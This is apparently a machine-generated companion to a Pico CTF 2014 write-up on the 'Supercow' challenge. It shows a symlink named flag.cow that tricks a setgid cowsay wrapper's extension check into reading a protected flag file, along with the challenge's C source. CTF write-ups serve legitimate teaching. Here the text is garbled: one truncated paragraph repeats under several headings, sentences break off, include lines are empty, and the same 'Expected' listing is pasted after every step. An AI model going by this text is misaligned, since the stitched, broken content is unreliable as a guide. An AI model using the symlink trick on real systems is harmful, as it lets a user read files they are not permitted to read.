# Pico CTF 2014 : Supercow

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-16A6A475D4D8ACE4`
> Repository: ctfs/write-ups-2014
> Original path: pico-ctf-2014/forensics/supercow-40/README.md
> Source: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/pico-ctf-2014/forensics/supercow-40/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `general`
**Platform:** Pico CTF 2014
**Difficulty:** 

## Description

We login to the Shell and checkout the directory in question: Let's try supercow with the files in the dir: And let's also check out supercow.c We observe that the C code checks if the file's extension is .cow and only then passes it on as an argument to our setgid cowsay. Since the supercow binary has the setgid bit on it is executed as its group user instead of our own user. So if we manage to pass the flag.txt to the binary and pass the check for the extension we should be able to read the flag with the permissions from group daedalus. The hint suggests using symlinks since we don't have any other (simple) way to read/copy the file or alter it's permissions or owner/group. We can do: The

## Concept

We login to the Shell and checkout the directory in question: Let's try supercow with the files in the dir: And let's also check out supercow.c We observe that the C code checks if the file's extension is .cow and only then passes it on as an argument to our setgid cowsay. Since the supercow binary has the setgid bit on it is executed as its group user instead of our own user. So if we manage to pass the flag.txt to the binary and pass the check for the extension we should be able to read the flag with the permissions from group daedalus. The hint suggests using symlinks since we don't have any other (simple) way to read/copy the file or alter it's permissions or owner/group. We can do: The

## Objective

Reproduce the documented solution for Pico CTF 2014 : Supercow and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write-up
- Write-up (command 2)
- Write-up (command 3)

## Tools

file

## Phases

### analysis: Write-up

We login to the Shell and checkout the directory in question: Let's try supercow with the files in the dir: And let's also check out supercow.c We observe that the C code checks if the file's extension is .cow and only then passes it on as an argument to our setgid cowsay. Since the supercow binary has the setgid bit on it is executed as its group user instead of our own user. So if we manage to pass the flag.txt to the binary and pass the check for the extension we should be able to read the fl

Documented artifact:
@shell:/home/daedalus$ ./supercow secret1.cow
 ____________

 ------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
@shell:/home/daedalus$ ./supercow secret2.cow
 ____________

 ------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
@shell:/home/daedalus$ ./supercow hint.cow
 ________________

 ----------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||
@shell:/home/daedalus$ ./supercow flag.txt
Filename must end in .cow

**Expected:** shell:/home/daedalus$ ls -la
total 36
drwxr-xr-x  2 root root     4096 Jul  6  2015 .
drwxr-xr-x 19 root root     4096 Jul  6  2015 ..
-r--r-----  1 root daedalus   26 Jul  6  2015 flag.txt
-r--r-----  1 root daedalus   15 Jul  6  2015 hint.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret1.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret2.cow
-rwxr-sr-x  1 root daedalus 7639 Jul  6  2015 supercow
-rw-r--r--  1 root root     1723 Jul  6  2015 supercow.c
...
ln -siv /home/daedalus/flag.txt ~/flag.cow

### analysis: Write-up (command 2)

We login to the Shell and checkout the directory in question: Let's try supercow with the files in the dir: And let's also check out supercow.c We observe that the C code checks if the file's extension is .cow and only then passes it on as an argument to our setgid cowsay. Since the supercow binary has the setgid bit on it is executed as its group user instead of our own user. So if we manage to pass the flag.txt to the binary and pass the check for the extension we should be able to read the fl

```text
@shell:/home/daedalus$ cat supercow.c
/*
 * The below isn't critical to solving the problem, but read on if
 * you're interested!
 *
 * You might be wondering - why is it that the supercow program is able
 * to read the /home/problemuser/secret1.cow file, but trying to read it
 * with:
 *
 * cat /home/problemuser/secret1.cow
 *
 * gives a permission denied error?
 *
 * supercow is a setgid program. This means that when you run supercow,
 * it runs with the privileges of problemuser instead of your user. That
 * is why the supercow program can access /home/problemuser/secret1.cow
 * (and potentially /home/problemuser/flag), even though it is not
 * readable by your normal user.
 *
 * $ ls -l supercow
 * -rwsr-xr-x 1 problemuser root [size in bytes] [last modified time] supercow
 *    ^ this s signifies that supercow is setgid. This means that
 *      supercow runs with the privileges of its owner user, which is
 *      problemuser.
 *
 * For more information about how this works, see
 * http://en.wikipedia.org/wiki/Setuid, or feel free to ask an organizer
 * :-)
 */
#include 
#include 
#include 
#include 
#include 
#include 

int main(int argc, char **argv) {
  if (argc < 2) {
    printf("Usage: super_cow [cow_file]\n");
    return 1;
  }

  char *file = argv[1];
  char *ext = strrchr(file, '.');
  if (ext == NULL || strcmp(ext, ".cow") != 0) {
    printf("Filename must end in .cow\n");
    return 1;
  }

  int fd = open(file, O_RDONLY);
  if (fd == -1) {
    perror("open");
    return 1;
  }

  dup2(fd, 0);

  gid_t gid = getegid();
  setregid(gid, gid);

  char *arg[] = { "/usr/games/cowsay", NULL };
  char *env[] = { NULL };
  execve(arg[0], arg, env);
  return 1;
}
```

**Expected:** shell:/home/daedalus$ ls -la
total 36
drwxr-xr-x  2 root root     4096 Jul  6  2015 .
drwxr-xr-x 19 root root     4096 Jul  6  2015 ..
-r--r-----  1 root daedalus   26 Jul  6  2015 flag.txt
-r--r-----  1 root daedalus   15 Jul  6  2015 hint.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret1.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret2.cow
-rwxr-sr-x  1 root daedalus 7639 Jul  6  2015 supercow
-rw-r--r--  1 root root     1723 Jul  6  2015 supercow.c
...
ln -siv /home/daedalus/flag.txt ~/flag.cow

### analysis: Write-up (command 3)

We login to the Shell and checkout the directory in question: Let's try supercow with the files in the dir: And let's also check out supercow.c We observe that the C code checks if the file's extension is .cow and only then passes it on as an argument to our setgid cowsay. Since the supercow binary has the setgid bit on it is executed as its group user instead of our own user. So if we manage to pass the flag.txt to the binary and pass the check for the extension we should be able to read the fl

Documented artifact:
@shell:/home/daedalus$ ./supercow ~/flag.cow
 ___________________________

 ---------------------------
        \   ^__^
         \  (oo)\_______
            (__)\       )\/\
                ||----w |
                ||     ||

**Expected:** shell:/home/daedalus$ ls -la
total 36
drwxr-xr-x  2 root root     4096 Jul  6  2015 .
drwxr-xr-x 19 root root     4096 Jul  6  2015 ..
-r--r-----  1 root daedalus   26 Jul  6  2015 flag.txt
-r--r-----  1 root daedalus   15 Jul  6  2015 hint.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret1.cow
-r--r-----  1 root daedalus   11 Jul  6  2015 secret2.cow
-rwxr-sr-x  1 root daedalus 7639 Jul  6  2015 supercow
-rw-r--r--  1 root root     1723 Jul  6  2015 supercow.c
...
ln -siv /home/daedalus/flag.txt ~/flag.cow

## Source

- Repository: `ctfs/write-ups-2014`
- Path: `pico-ctf-2014/forensics/supercow-40/README.md`
- Commit: `b02bcbb2737907dd0aa39c5d4df1d1e270958f54`
- URL: https://github.com/ctfs/write-ups-2014/blob/b02bcbb2737907dd0aa39c5d4df1d1e270958f54/pico-ctf-2014/forensics/supercow-40/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
